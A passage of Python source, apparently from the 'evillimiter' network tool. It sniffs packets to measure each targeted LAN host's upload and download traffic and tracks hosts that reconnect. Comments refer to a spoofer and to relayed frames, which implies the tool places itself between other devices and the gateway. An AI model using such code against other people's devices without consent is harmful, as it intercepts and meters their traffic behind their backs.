            self.download_total_size = ByteValue(download_bytes)
            self.download_total_count = download_count

    class _Traffic(object):
        __slots__ = ('up_bytes', 'down_bytes', 'up_packets', 'down_packets',
                     'last_time', 'last_up_bytes', 'last_down_bytes')

        def __init__(self):
            self.up_bytes = 0
            self.down_bytes = 0
            self.up_packets = 0
            self.down_packets = 0
            self.last_time = time.monotonic()
            self.last_up_bytes = 0
            self.last_down_bytes = 0

    def __init__(self, interface, interval, local_mac=None):
        self.interface = interface
        self.interval = interval
        self._local_mac = (local_mac or '').lower() or None

        self._host_result_dict = {}
        self._host_result_lock = threading.RLock()
        self._by_mac = {}
        self._by_ip4 = {}
        self._by_v6 = {}

        self._sniff_lock = threading.Lock()
        self._sniffer = None
        self._running = False

    # ------------------------------------------------------------------ host index

    def _index_host_locked(self, host):
        self._by_mac[host.mac.lower()] = host
        self._by_ip4[host.ip] = host
        for addr in list(getattr(host, 'v6addrs', ()) or ()):
            self._by_v6[addr] = host

    def _unindex_host_locked(self, host):
        if self._by_mac.get(host.mac.lower()) is host:
            self._by_mac.pop(host.mac.lower(), None)
        for addr, owner in list(self._by_ip4.items()):
            if owner is host:
                self._by_ip4.pop(addr, None)
        for addr in list(getattr(host, 'v6addrs', ()) or ()):
            if self._by_v6.get(addr) is host:
                self._by_v6.pop(addr, None)

    def add(self, host):
        with self._host_result_lock:
            if host not in self._host_result_dict:
                self._host_result_dict[host] = self._Traffic()
            self._index_host_locked(host)
            running = self._running
        if running:
            self._ensure_sniffer()

    def remove(self, host):
        with self._host_result_lock:
            self._host_result_dict.pop(host, None)
            self._unindex_host_locked(host)

    def replace(self, old_host, new_host):
        with self._host_result_lock:
            aliases = [addr for addr, owner in self._by_ip4.items()
                       if owner is old_host and addr != old_host.ip]
            self._unindex_host_locked(new_host)
            if old_host in self._host_result_dict:
                self._host_result_dict[new_host] = self._host_result_dict.pop(old_host)
            self._unindex_host_locked(old_host)
            if new_host in self._host_result_dict:
                self._index_host_locked(new_host)
                for addr in aliases:
                    self._by_ip4[addr] = new_host

    # ------------------------------------------------------------------ lifecycle

    def start(self):
        with self._host_result_lock:
            if self._running:
                return
            self._running = True
            has_hosts = bool(self._host_result_dict)
        if has_hosts:
            self._ensure_sniffer()

    def _ensure_sniffer(self):
        with self._sniff_lock:
            with self._host_result_lock:
                if not self._running or self._sniffer is not None or not self._host_result_dict:
                    return
            sniffer = AsyncSniffer(
                iface=self.interface,
                filter='ip or ip6',
                prn=self._pkt_handler,
                store=False,
                promisc=False,
            )
            try:
                sniffer.start()
            except Exception:
                _quiet_call(sniffer.stop)
                return
            with self._host_result_lock:
                if self._running and self._host_result_dict:
                    self._sniffer = sniffer
                    return
            _quiet_call(sniffer.stop)

    def stop(self):
        with self._host_result_lock:
            self._running = False
            sniffer, self._sniffer = self._sniffer, None
        if sniffer is not None:
            _quiet_call(sniffer.stop)

    # ------------------------------------------------------------------ accounting

    def get(self, host):
        with self._host_result_lock:
            traffic = self._host_result_dict.get(host)
            if traffic is None:
                return None
            now = time.monotonic()
            elapsed = max(now - traffic.last_time, 1e-9)
            upload_rate = int((traffic.up_bytes - traffic.last_up_bytes) * 8 / elapsed)
            download_rate = int((traffic.down_bytes - traffic.last_down_bytes) * 8 / elapsed)
            traffic.last_time = now
            traffic.last_up_bytes = traffic.up_bytes
            traffic.last_down_bytes = traffic.down_bytes
            return self.BandwidthMonitorResult(
                upload_rate=upload_rate,
                upload_bytes=traffic.up_bytes,
                upload_count=traffic.up_packets,
                download_rate=download_rate,
                download_bytes=traffic.down_bytes,
                download_count=traffic.down_packets,
            )

    def _lookup_v6_locked(self, addr):
        host = self._by_v6.get(addr)
        if host is not None:
            if host in self._host_result_dict:
                return host
            self._by_v6.pop(addr, None)
        # Addresses can be learned by the spoofer/forwarder after add(); refresh lazily.
        for host in self._host_result_dict:
            if addr in (getattr(host, 'v6addrs', ()) or ()):
                self._by_v6[addr] = host
                return host
        return None

    def _learn_ipv4_alias_locked(self, host, src_ip):
        if not src_ip or src_ip == '0.0.0.0' or self._by_ip4.get(src_ip) is host:
            return
        try:
            address = ipaddress.IPv4Address(src_ip)
        except ValueError:
            return
        # Only local addresses can be a host's secondary LAN address; this
        # avoids treating an external destination as owned by the gateway.
        if address.is_private or address.is_link_local or address.is_loopback:
            self._by_ip4[src_ip] = host

    def _count_locked(self, host, upload, pkt_len):
        traffic = self._host_result_dict.get(host)
        if traffic is None:
            return
        if upload:
            traffic.up_bytes += pkt_len
            traffic.up_packets += 1
        else:
            traffic.down_bytes += pkt_len
            traffic.down_packets += 1

    def _pkt_handler(self, pkt):
        eth = pkt.getlayer(Ether)
        src_mac = eth.src.lower() if eth is not None else ''
        dst_mac = eth.dst.lower() if eth is not None else ''
        if self._local_mac is not None and src_mac == self._local_mac:
            return  # our own re-injected relay frames are not target traffic

        ip = pkt.getlayer(IP)
        ip6 = None if ip is not None else pkt.getlayer(IPv6)
        if ip is None and ip6 is None:
            return
        pkt_len = len(pkt)

        with self._host_result_lock:
            src_host = self._by_mac.get(src_mac)
            if ip is not None:
                dst_host = self._by_ip4.get(ip.dst)
                if src_host is not None:
                    self._learn_ipv4_alias_locked(src_host, ip.src)
                    self._count_locked(src_host, True, pkt_len)
            else:
                src6 = ip6.src
                if src_host is not None:
                    if src6 and src6 != '::' and not src6.lower().startswith('ff'):
                        _v6_addresses(src_host).add(src6)
                        self._by_v6[src6] = src_host
                    self._count_locked(src_host, True, pkt_len)
                dst_host = self._lookup_v6_locked(ip6.dst)

            if dst_host is None:
                dst_host = self._by_mac.get(dst_mac)
            if dst_host is not None and dst_host is not src_host:
                self._count_locked(dst_host, False, pkt_len)


class HostWatcher(object):
    def __init__(self, host_scanner, reconnection_callback):
        self._scanner = host_scanner
        self._reconnection_callback = reconnection_callback
        self._hosts = set()
        self._hosts_lock = threading.Lock()

        self._interval = 45
        self._iprange = None
        self._settings_lock = threading.Lock()

        self._log_list = []
        self._log_list_lock = threading.Lock()

        self._running = False
        self._stop_event = threading.Event()
        self._thread = None
        self._lifecycle_lock = threading.Lock()

    @property
    def interval(self):
        with self._settings_lock:
            return self._interval

    @interval.setter
    def interval(self, value):
        with self._settings_lock:
            self._interval = value

    @property
    def iprange(self):
        with self._settings_lock:
            return self._iprange

    @iprange.setter
    def iprange(self, value):
        with self._settings_lock:
            self._iprange = value

    @property
    def hosts(self):
        with self._hosts_lock:
            return self._hosts.copy()

    @property
    def log_list(self):
        with self._log_list_lock:
            return self._log_list.copy()

    def add(self, host):
        with self._hosts_lock:
            self._hosts.add(host)
        host.watched = True

    def remove(self, host):
        with self._hosts_lock:
            self._hosts.discard(host)
        host.watched = False

    def start(self):
        with self._lifecycle_lock:
            if self._running:
                return
            self._stop_event = threading.Event()
            self._running = True
            self._thread = threading.Thread(
                target=self._watch, args=(self._stop_event,),
                name='evillimiter-watch', daemon=True)
            self._thread.start()

    def stop(self):
        with self._lifecycle_lock:
            self._running = False
            self._stop_event.set()
            thread, self._thread = self._thread, None
        if thread is not None and thread is not threading.current_thread():
            # The event wakes the interval sleep immediately; bound the wait for
            # an in-flight ARP scan so shutdown cannot hang the UI.
            thread.join(timeout=5.0)

    def _watch(self, stop_event):
        while not stop_event.is_set():
            with self._hosts_lock:
                hosts = self._hosts.copy()

            if hosts and not stop_event.is_set():
                try:
                    reconnected_hosts = self._scanner.scan_for_reconnects(hosts, self.iprange)
                except Exception:
                    reconnected_hosts = {}
                for old_host, new_host in reconnected_hosts.items():
                    if stop_event.is_set():
                        return
                    try:
                        self._reconnection_callback(old_host, new_host)
                    except Exception:
                        continue
                    with self._log_list_lock:
                        self._log_list.append({
                            'old': old_host,
                            'new': new_host,
                            'time': time.strftime('%Y-%m-%d %H:%M %p'),
                        })

            if stop_event.wait(max(0.05, self.interval)):
                return
